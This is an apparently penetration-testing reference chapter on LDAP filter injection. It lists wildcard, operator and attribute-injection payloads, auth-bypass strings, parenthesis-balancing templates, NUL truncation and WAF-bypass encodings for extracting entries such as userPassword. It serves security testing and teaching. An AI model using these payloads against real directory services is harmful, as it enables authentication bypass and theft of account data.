# Filter Manipulation & WAF / Blacklist Bypass

The mechanics of rewriting an LDAP filter: the wildcard, operator injection, parenthesis
balancing, attribute injection, NUL truncation, and how to defeat filters/WAFs that only
strip the "obvious" characters. Everything here assumes a **search-filter** context
(RFC 4515); DN specifics are in `03` §F.

---

## 1. The wildcard `*` — the engine of LDAP injection

`*` is a **substring wildcard** in a filter value. It is to LDAP what `OR 1=1` is to SQLi:

| Payload | Resulting clause | Effect |
|---------|------------------|--------|
| `*` | `(cn=*)` | every entry with a `cn` (full enumeration) |
| `a*` | `(cn=a*)` | entries whose cn starts with "a" (narrowing → blind extraction) |
| `*a*` | `(cn=*a*)` | contains "a" |
| `*@corp.com` | `(mail=*@corp.com)` | all corp emails |
| `attr=*` | `(attr=*)` | **presence** — entries that *have* the attribute |

⚑ `*` is literal in a **DN**, so if it does nothing, re-check whether you're in a DN
context (`02` §4). If the app escapes it to `\2a`, you're blocked on the value side — pivot
to operator/structure injection or a WAF bypass (§6).

## 2. Operator injection — `&`, `|`, `!`

Prefix notation means logic is just the tree of parenthesised clauses. Close your clause,
then inject operators:

```
Original:  (cn=‹INPUT›)
INPUT = *)(|(cn=*            →  (cn=*)(|(cn=*            add an always-true OR branch
INPUT = *)(&(objectClass=*)  →  (cn=*)(&(objectClass=*)  add an AND clause
INPUT = *)(!(cn=zzzz)        →  (cn=*)(!(cn=zzzz)        negate (invert a deny clause)
```

**De Morgan for blocked operators.** If `|` is filtered, simulate OR with double-NOT:
`(!(!(A)))` ≈ `A`, and `(!(&(!(A))(!(B))))` ≈ `(|(A)(B))`. If `&` is filtered, the outer
AND the app already wrote is usually enough — just add OR branches.

**Empty operator = absolute true.** `(&)` (empty AND) and `(|)` (empty OR) evaluate as
always-true/always-false on many servers — hence `admin)(&)` for auth bypass.

## 3. Parenthesis balancing — the discipline that makes payloads work

An unbalanced filter simply errors; that is a **false negative**, not "not vulnerable".
Model the app's template and count:

```
Template:   (&(uid=‹USER›)(userPassword=‹PASS›))
            ^1           close  ^2 app appends ))  at the very end

USER = *)(uid=*))(|(uid=*
Full filter becomes:
   (&(uid= *)(uid=*))(|(uid=* )(userPassword=‹PASS›))
         └─close uid─┘└close &─┘└ new OR branch ───────┘ balanced by the app's final ))
```

Techniques for getting the count right:
- **Re-open a clause at the end** (`...(|(uid=*`) so the app's trailing `)` closes *your*
  new clause instead of leaving yours short.
- **NUL-truncate** (`...))%00`) so the app's appended `)` are discarded (native back-ends).
- **Iterate paren counts**: send the same logical payload with `)`, `))`, `)))` and watch
  which one flips from "error" to "works".

## 4. Attribute injection

Beyond values, you can inject **attribute names and whole clauses**:

- **Add a secret-attribute clause** to confirm/leak it: `*)(userPassword=*`,
  `*)(objectClass=*`, `*)(memberOf=*`.
- **objectClass pivot** to select entry types: `*)(objectClass=person)`,
  `*)(objectClass=user)` (AD), `*)(objectClass=inetOrgPerson)` (OpenLDAP).
- **Requested-attributes** (if the app exposes a fields list): add `userPassword`,
  `memberOf`, `mail`, `description` so they render.

Default attribute wordlist to inject as `*)(‹ATTR›=*` (PayloadsAllTheThings):
```
userPassword  surname  name  cn  sn  objectClass  mail  givenName  commonName
```
Extend for AD: `sAMAccountName userPrincipalName userAccountControl memberOf
servicePrincipalName description displayName`.

## 5. NUL byte & terminator tricks

```
*)(uid=*))%00         truncate the filter in native/C libs (drops app's tail)
%00                   raw NUL (URL-encoded); also try \00 (RFC 4515 escape form)
```
⚑ Effectiveness depends on the back-end: pure-Java/.NET libraries usually treat the
string whole (NUL doesn't truncate), while JNI/native OpenLDAP client wrappers may stop at
NUL. Test it; don't assume.

## 6. WAF / blacklist bypass ladder

Climb when a metacharacter is stripped or the payload is blocked:

1. **Hex-escape the char you need** — RFC 4515 lets `\2a`=`*`, `\28`=`(`, `\29`=`)`,
   `\5c`=`\`. If the app *decodes* escapes before building the filter, these smuggle the
   metachar past a literal-`*` blacklist.
2. **Double / mixed URL-encode** — `%252a`→`%2a`→`*` when a front proxy decodes once and
   the app decodes again.
3. **NUL truncation** (§5) — also drops any WAF-inspected tail after your injection.
4. **Operator substitution** — blocked `|` → double-NOT; blocked `=` → `~=` / `>=` / `<=`
   / extensible `:=`.
5. **Attribute-name case / whitespace** — `UserPassword`, ` userpassword `,
   `USERPASSWORD` (names are case-insensitive, many parsers trim spaces).
6. **Presence over value** — if value matching is filtered, `(attr=*)` still enumerates.
7. **Parameter pollution / multipart split** — fragment the payload across duplicate
   params the app concatenates (`?q=*)(&q=uid=*))(|(uid=*`).
8. **Shorten to a bare `*`** — defeats max-length / "no special sequences" rules while
   still achieving match-all.

## 7. Extensible match (`:=`) — advanced rewriting

The extensible-match form `(attr:‹rule-OID›:=value)` (and the attribute-less
`(:‹rule›:=value)`) lets you select matching rules the app never intended:

```
(cn:caseExactMatch:=Admin)                         force case-exact
(:caseIgnoreMatch:=admin)                          match across ALL attributes
(userPassword:2.5.13.18:=\xx)                       octetStringMatch, byte-exact (blind)
(userAccountControl:1.2.840.113556.1.4.803:=2)      AD bitwise-AND flag test
(memberOf:1.2.840.113556.1.4.1941:=cn=admins,...)   AD nested-group chain
```
This is both an impact primitive (AD abuse, `03` §G) and a bypass (different syntax the
WAF's `=`-based rules don't model).

> Keep manipulation scoped: a single `*` to prove enumeration and one balanced auth-bypass
> string is enough for a report. Don't dump the whole directory on a live target.
